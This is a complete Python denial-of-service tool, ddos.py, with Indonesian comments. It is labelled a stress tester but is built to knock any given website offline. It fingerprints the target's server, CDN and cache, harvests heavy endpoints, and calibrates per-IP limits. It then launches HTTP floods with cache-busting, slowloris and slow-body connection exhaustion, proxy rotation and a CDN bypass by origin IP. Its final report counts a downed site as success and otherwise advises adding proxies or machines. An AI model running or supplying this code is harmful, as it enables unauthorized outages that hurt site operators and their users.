#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ddos.py — stress tester universal, auto-fingerprint + auto-tune.
Satu argumen: --url. Sisanya otomatis.

    pip install requests
    python3 ddos.py --url https://target.com
    python3 ddos.py --url https://target.com --dry-run        # hanya profiling
    python3 ddos.py --url https://target.com --origin 1.2.3.4 # tembus CDN
    python3 ddos.py --url https://target.com --proxies p.txt --duration 300

Skrip ini: fingerprint -> discovery -> scoring -> kalibrasi -> serang -> laporan.
"""

import argparse, json, random, socket, ssl, string, sys, threading, time, urllib.parse
from collections import Counter, deque
from html.parser import HTMLParser

import requests, urllib3
from requests.adapters import HTTPAdapter
urllib3.disable_warnings()

STOP = threading.Event(); LOCK = threading.Lock()

R, G, Y, B, M, DIM, BOLD, X = ("\033[91m","\033[92m","\033[93m","\033[94m",
                               "\033[95m","\033[2m","\033[1m","\033[0m")
COLOR = True
def paint(c, t): return f"{c}{t}{X}" if COLOR else t

UA = [
 "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36",
 "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
 "Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0",
 "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 Version/17.4 Mobile Safari/604.1",
 "Mozilla/5.0 (Linux; Android 14) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Mobile Safari/537.36",
]
DYNAMIC_EXT = (".php",".asp",".aspx",".jsp",".cgi",".pl",".do",".action",".cfm",".py",".rb")
HEAVY_EXT   = (".pdf",".zip",".rar",".7z",".iso",".mp4",".mkv",".avi",".tar",".gz",".docx",".xlsx",".pptx",".jpg",".png")
SLOWLORIS_SERVERS = ("apache","gunicorn","uvicorn","tomcat","jetty","openresty")


def rnd(n=8): return "".join(random.choices(string.ascii_lowercase+string.digits, k=n))


# --------------------------------------------------------------- statistik ---
class Stats:
    def __init__(self):
        self.ok=0; self.fail=0; self.codes=Counter(); self.lat=deque(maxlen=400)
        self.win=deque(maxlen=200); self.bytes=0; self.held=0
        self.t0=time.time(); self.prev_ok=0; self.prev_t=self.t0; self.rps=0.0
    def hit(self, ok, code=None, latency=0.0, nbytes=0):
        with LOCK:
            self.ok += ok; self.fail += (not ok)
            if code is not None: self.codes[code]+=1
            if latency: self.lat.append(latency)
            self.win.append(1 if ok else 0); self.bytes += nbytes
    def err_ratio(self, n=60):
        with LOCK:
            w = list(self.win)[-n:]
            return 0.0 if not w else 1 - sum(w)/len(w)
    def snap(self):
        with LOCK:
            now=time.time(); dt=now-self.prev_t
            if dt>=0.5:
                self.rps=(self.ok-self.prev_ok)/dt; self.prev_ok,self.prev_t=self.ok,now
            avg=sum(self.lat)/len(self.lat) if self.lat else 0
            return (self.ok,self.fail,self.rps,avg*1000,dict(self.codes),self.held,
                    self.bytes,now-self.t0)
STATS = Stats()


# ------------------------------------------------- semaphore yang bisa diatur -
class Sem:
    def __init__(self, n):
        self.n=n; self.cur=n; self.c=threading.Condition()
    def acquire(self):
        with self.c:
            while self.cur<=0 and not STOP.is_set(): self.c.wait(0.3)
            self.cur-=1
    def release(self):
        with self.c:
            self.cur+=1; self.c.notify()
    def set(self, n):
        with self.c:
            n=max(1,int(n))
            if n>self.n: self.n=n
            self.cur += n-self.cur if n>self.cur else 0
            self.cur = max(1, min(self.cur, n)); self.c.notify_all()
    def get(self):
        with self.c: return self.n


# ------------------------------------------------------------ fingerprint ----
def fingerprint(session, url, args):
    info={"server":"?","cdn":None,"cache":False,"waf":None,"h2":False,
          "status":0,"url":url,"slowloris_ok":False}
    try:
        r=session.get(url, timeout=args.timeout, allow_redirects=True)
        h={k.lower():v for k,v in r.headers.items()}
        info["status"]=r.status_code; info["server"]=h.get("server","?")
        info["url"]=r.url
        if any(k in h for k in ("cf-ray","x-sucuri-id","x-akamai-transformed","x-cache","x-fastly-request-id","x-azure-ref")):
            info["cdn"]=", ".join(k for k in h if k in ("cf-ray","x-sucuri-id","x-akamai-transformed","x-cache","x-fastly-request-id","x-azure-ref"))
        if h.get("age") or h.get("x-cache") or "hit" in h.get("x-litespeed-cache","") or "hit" in h.get("cf-cache-status","").lower():
            info["cache"]=True
        if h.get("x-powered-by") or "mod_security" in h.get("server","").lower(): info["waf"]=h.get("x-powered-by","mod_security")
        if "h2" in h.get("alt-svc","") or "h3" in h.get("alt-svc",""): info["h2"]=True
        info["slowloris_ok"]=any(s in info["server"].lower() for s in SLOWLORIS_SERVERS)
        info["html"]=r.text[:400000]
    except Exception as e:
        info["error"]=str(e); info["html"]=""
    return info


# ---------------------------------------------------------------- discovery --
class Collector(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms=[]; self.links=[]; self.assets=[]; self._cur=None
    def handle_starttag(self, tag, attrs):
        d={k:(v or "") for k,v in attrs}
        if tag=="form":
            self._cur={"action":d.get("action",""),"method":(d.get("method") or "get").lower(),"fields":[]}
            self.forms.append(self._cur)
        elif tag in ("input","textarea","select") and self._cur is not None and d.get("name"):
            self._cur["fields"].append(d["name"])
        if tag=="a" and d.get("href"): self.links.append(d["href"])
        if tag in ("script","img","link","source","video","audio","iframe"):
            u=d.get("src") or d.get("href") or d.get("data")
            if u: self.assets.append(u)


def discover(session, base, html, args):
    """Panen form, endpoint berparameter, dan aset berat. Kembalikan target berperingkat."""
    p=Collector()
    try: p.feed(html)
    except Exception: pass
    host=urllib.parse.urlparse(base).netloc
    dyn, posts, assets = [], [], []

    def same(u):
        n=urllib.parse.urlparse(u).netloc
        return n=="" or n==host

    for href in p.links[:400]:
        u=urllib.parse.urljoin(base, href)
        if not same(u): continue
        q=urllib.parse.urlparse(u).query
        if q:
            dyn.append((u, 3+len(urllib.parse.parse_qs(q))))
        elif u.lower().split("?")[0].endswith(DYNAMIC_EXT):
            dyn.append((u, 2))

    for f in p.forms:
        if not f["fields"]: continue
        u=urllib.parse.urljoin(base, f["action"] or base)
        if not same(u): continue
        score = 4 if f["method"]=="post" else 3
        (posts if f["method"]=="post" else dyn).append((u, score+len(f["fields"])))

    for a in p.assets:
        u=urllib.parse.urljoin(base, a)
        if not same(u) or not u.lower().split("?")[0].endswith(HEAVY_EXT): continue
        assets.append(u)

    # ukur aset terberat
    sized=[]
    for u in assets[:12]:
        try:
            r=session.head(u, timeout=args.timeout, allow_redirects=True)
            sized.append((u, int(r.headers.get("content-length",0) or 0)))
        except Exception: pass
    sized=[s for s in sorted(sized, key=lambda x:-x[1]) if s[1]>0][:3]

    dyn = sorted(dict(dyn).items(), key=lambda x:-x[1])
    if not dyn: dyn=[(base, 1)]
    return {"dynamic":[u for u,_ in dyn[:8]], "post":[u for u,_ in posts[:4]],
            "assets":[u for u,_ in sized], "forms":p.forms[:4]}


def with_buster(url, on, n=8):
    if not on: return url
    sep = "&" if "?" in url else "?"
    return f"{url}{sep}{rnd(4)}={rnd(n)}"


# ------------------------------------------------------------------ worker ---
def new_session(args, proxy=None):
    s=requests.Session()
    s.headers.update({"User-Agent":random.choice(UA),"Accept":"*/*",
                      "Accept-Encoding":"gzip, deflate","Connection":"keep-alive"})
    ad=HTTPAdapter(pool_connections=4,pool_maxsize=16,max_retries=0)
    s.mount("http://",ad); s.mount("https://",ad); s.verify=not args.insecure
    if proxy: s.proxies={"http":proxy,"https":proxy}
    if args.origin: s.headers["Host"]=args.hostname
    return s


def http_worker(ctx):
    args, sem = ctx["args"], ctx["sem"]
    session=new_session(args, random.choice(ctx["proxies"]) if ctx["proxies"] else None)
    while not STOP.is_set():
        sem.acquire()
        if STOP.is_set(): sem.release(); break
        t=time.time()
        try:
            roll=random.random(); url=None
            if roll < args.mix_post and ctx["post"]:
                url=with_buster(random.choice(ctx["post"]), args.buster)
                r=session.post(url, data={f"f{rnd(4)}":rnd(10),"keywords":rnd(8),"search":"search"},
                               timeout=args.timeout)
            elif roll < args.mix_post+args.mix_asset and ctx["assets"]:
                url=random.choice(ctx["assets"])
                r=session.get(url, timeout=args.timeout); r.content
            else:
                url=with_buster(random.choice(ctx["dynamic"]), args.buster)
                r=session.get(url, timeout=args.timeout)
            STATS.hit(r.status_code<400, r.status_code, time.time()-t,
                      len(r.content) if r.status_code<400 else 0)
        except Exception:
            STATS.hit(False, latency=time.time()-t)
        finally:
            sem.release()
    session.close()


def slowbody_worker(ctx):
    """Header lengkap + Content-Length besar, badan menetes -> tahan proses app."""
    args=ctx["args"]; host=ctx["host"]; port=ctx["port"]; path=ctx["path"]
    while not STOP.is_set():
        sock=None
        try:
            sock=socket.create_connection((host,port), timeout=args.timeout)
            if args.tls:
                c=ssl.create_default_context(); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE
                sock=c.wrap_socket(sock, server_hostname=host)
            body_len=random.randint(200000, 2000000)
            req=(f"POST {path}?{rnd(6)} HTTP/1.1\r\nHost: {ctx['hosthdr']}\r\n"
                 f"User-Agent: {random.choice(UA)}\r\nContent-Type: application/x-www-form-urlencoded\r\n"
                 f"Content-Length: {body_len}\r\nConnection: keep-alive\r\n\r\n")
            sock.sendall(req.encode())
            with LOCK: STATS.held+=1
            STATS.hit(True)
            for _ in range(body_len//10):
                if STOP.is_set(): break
                sock.sendall(b"a"*10); STATS.hit(True); time.sleep(args.hold)
        except Exception:
            STATS.hit(False)
        finally:
            with LOCK: STATS.held=max(0,STATS.held-1)
            if sock:
                try: sock.close()
                except Exception: pass


def slowloris_worker(ctx):
    args=ctx["args"]; host=ctx["host"]; port=ctx["port"]
    while not STOP.is_set():
        sock=None
        try:
            sock=socket.create_connection((host,port), timeout=args.timeout)
            if args.tls:
                c=ssl.create_default_context(); c.check_hostname=False; c.verify_mode=ssl.CERT_NONE
                sock=c.wrap_socket(sock, server_hostname=host)
            sock.sendall(f"GET /?{rnd()} HTTP/1.1\r\nHost: {ctx['hosthdr']}\r\n".encode())
            sock.sendall(f"User-Agent: {random.choice(UA)}\r\n".encode())
            sock.sendall(b"Accept: text/html\r\n")
            with LOCK: STATS.held+=1
            STATS.hit(True)
            while not STOP.is_set():
                time.sleep(args.hold); sock.sendall(f"X-{rnd(4)}: {rnd(6)}\r\n".encode())
                STATS.hit(True)
        except Exception:
            STATS.hit(False)
        finally:
            with LOCK: STATS.held=max(0,STATS.held-1)
            if sock:
                try: sock.close()
                except Exception: pass


# -------------------------------------------------------------- kalibrasi ----
def calibrate(ctx, args):
    """Cari batas koneksi per-IP: naikkan konkurensi sampai error/latensi meledak."""
    session=new_session(args)
    url=ctx["dynamic"][0]; base_lat=[]
    for _ in range(3):
        t=time.time()
        try: session.get(with_buster(url,args.buster), timeout=args.timeout)
        except Exception: pass
        base_lat.append(time.time()-t)
    base=sorted(base_lat)[len(base_lat)//2] or 0.3
    print(paint(DIM, f"  baseline latensi {base*1000:.0f} ms"))

    best=2; n=2
    while n<=args.max_threads and not STOP.is_set():
        errs=hits=0; lats=[]
        def job():
            nonlocal errs,hits
            s=new_session(args)
            for _ in range(3):
                t=time.time()
                try:
                    r=s.get(with_buster(url,args.buster), timeout=args.timeout)
                    hits+=1
                    if r.status_code>=400: errs+=1
                except Exception:
                    hits+=1; errs+=1
                lats.append(time.time()-t)
            s.close()
        ths=[threading.Thread(target=job, daemon=True) for _ in range(n)]
        [t.start() for t in ths]; [t.join() for t in ths]
        ratio=errs/max(hits,1); med=sorted(lats)[len(lats)//2] if lats else base
        print(paint(DIM, f"  conc={n:<4} err={ratio*100:5.1f}%  lat={med*1000:6.0f} ms"))
        if ratio>0.15 or med>base*8: break
        best=n; n*=2
    session.close()
    conc=max(2,int(best*0.8))
    print(paint(Y, f"  konkurensi dipilih: {conc} (batas terdeteksi ~{best})"))
    return conc


# ---------------------------------------------------------------- controller -
def controller(sem, args):
    up_streak=0
    while not STOP.is_set():
        time.sleep(2)
        e=STATS.err_ratio()
        if e>0.15:
            sem.set(max(2, sem.get()*0.7)); up_streak=0
        elif e<0.02:
            up_streak+=1
            if up_streak>=3:
                sem.set(min(args.max_threads, sem.get()+2)); up_streak=0


def printer():
    spin="|/-\\"; i=0
    while not STOP.is_set():
        ok,fail,rps,lat,codes,held,nb,up=STATS.snap()
        top=" ".join(f"{c}:{n}" for c,n in sorted(codes.items(), key=lambda x:-x[1])[:4]) or "-"
        sys.stdout.write("\r"+f"{spin[i%4]} {up:5.0f}s ok={ok} gagal={fail} rps={rps:7.1f} "
                         f"lat={lat:6.0f}ms koneksi={held} mb={nb/1048576:7.1f} [{top}]".ljust(140))
        sys.stdout.flush(); i+=1; time.sleep(1)
    print()


# -------------------------------------------------------------------- main ---
def main():
    global COLOR
    ap=argparse.ArgumentParser(description="Stress tester universal (auto-tune)")
    ap.add_argument("--url", required=True)
    ap.add_argument("--duration", type=int, default=60)
    ap.add_argument("--max-threads", type=int, default=200)
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--hold", type=float, default=8.0)
    ap.add_argument("--proxies")
    ap.add_argument("--origin", help="IP origin (tembus CDN)")
    ap.add_argument("--mode", default="auto",
                    choices=["auto","flood","post","slowbody","slowloris","bandwidth","mixed"])
    ap.add_argument("--mix-post", type=float, default=0.15)
    ap.add_argument("--mix-asset", type=float, default=0.05)
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--insecure", action="store_true")
    ap.add_argument("--json", metavar="FILE")
    ap.add_argument("--no-color", action="store_true")
    args=ap.parse_args()

    COLOR = not args.no_color and sys.stdout.isatty()
    p=urllib.parse.urlparse(args.url)
    args.hostname=p.hostname; args.tls=(p.scheme=="https")
    host=p.hostname; port=p.port or (443 if args.tls else 80)

    base = args.url
    if args.origin:
        base=f"{p.scheme}://{args.origin}{p.path or '/'}"
        if p.query: base+=f"?{p.query}"

    session=new_session(args)
    print(paint(BOLD,"=== fingerprint ===")); print(f"target : {args.url}")
    fp=fingerprint(session, base, args)
    if fp.get("error"):
        print(paint(R,f"  gagal konek: {fp['error']}")); return 3
    print(f"  server      : {fp['server']}")
    print(f"  cdn         : {fp['cdn'] or 'tidak ada (origin terbuka)'}")
    print(f"  cache       : {'aktif -> pakai cache-buster' if fp['cache'] else 'tidak terdeteksi'}")
    print(f"  waf/hint    : {fp['waf'] or '-'}   http2/3: {fp['h2']}   status: {fp['status']}")
    args.buster = fp["cache"]

    print(paint(BOLD,"\n=== discovery ==="))
    d=discover(session, base, fp.get("html",""), args)
    print(f"  endpoint dinamis : {len(d['dynamic'])}  (contoh: {d['dynamic'][0][:90]})")
    print(f"  form POST        : {len(d['post'])}")
    print(f"  aset berat       : {len(d['assets'])}")
    if d["assets"]: print(paint(DIM,f"  terberat: {d['assets'][0][:100]}"))
    session.close()

    mode=args.mode
    if mode=="auto":
        if fp["slowloris_ok"]: mode="mixed"
        elif fp["server"].lower().startswith("litespeed"): mode="mixed"
        else: mode="flood"
    print(paint(BOLD,f"\n=== kalibrasi ({mode}) ==="))
    if mode in ("slowbody","slowloris"):
        conc=args.max_threads
        print(paint(DIM,f"  mode koneksi tahan: {conc} slot"))
    else:
        conc=calibrate({"dynamic":d["dynamic"]}, args)
    if args.dry_run:
        print(paint(G,"\n[dry-run] profil selesai")); return 0

    sem=Sem(conc)
    ctx={"args":args,"sem":sem,"dynamic":d["dynamic"],"post":d["post"] or d["dynamic"],
         "assets":d["assets"],"proxies":[l.strip() for l in open(args.proxies)] if args.proxies else [],
         "host":host,"port":port,"hosthdr":args.hostname,
         "path":urllib.parse.urlparse(d["dynamic"][0]).path or "/"}

    print(paint(BOLD,f"\n=== serang: {mode} / {conc} slot / {args.duration}s ==="))
    threading.Thread(target=printer, daemon=True).start()
    threading.Thread(target=controller, args=(sem,args), daemon=True).start()

    target_fn = {"slowbody":slowbody_worker,"slowloris":slowloris_worker}.get(mode, http_worker)
    for _ in range(args.max_threads if mode not in ("slowbody","slowloris") else conc):
        threading.Thread(target=target_fn, args=(ctx,), daemon=True).start()

    try: time.sleep(args.duration)
    except KeyboardInterrupt: print("\n[!] stop")
    STOP.set(); time.sleep(1.2)

    ok,fail,rps,lat,codes,held,nb,up=STATS.snap()
    print(paint(BOLD,"\n=== laporan ==="))
    print(f"durasi {up:.0f}s | sukses {ok} | gagal {fail} | rps {ok/up if up else 0:.1f} | "
          f"lat {lat:.0f}ms | {nb/1048576:.1f} MB | {dict(codes) or '-'}")
    rasio=fail/(ok+fail)*100 if (ok+fail) else 0
    if rasio>40: print(paint(R+BOLD,"VERDICT: situs DOWN / tidak melayani"))
    elif rasio>15: print(paint(Y+BOLD,"VERDICT: tertekan berat, tambah durasi atau proxy"))
    else: print(paint(G+BOLD,"VERDICT: masih hidup, tambah proxy/mesin"))
    if args.json:
        json.dump({"url":args.url,"mode":mode,"ok":ok,"fail":fail,"rps":ok/up if up else 0,
                   "codes":dict(codes)}, open(args.json,"w"), indent=2)
        print(paint(DIM,f"json: {args.json}"))
    return 1 if rasio>40 else 0


if __name__=="__main__":
    try: sys.exit(main())
    except KeyboardInterrupt: sys.exit(3)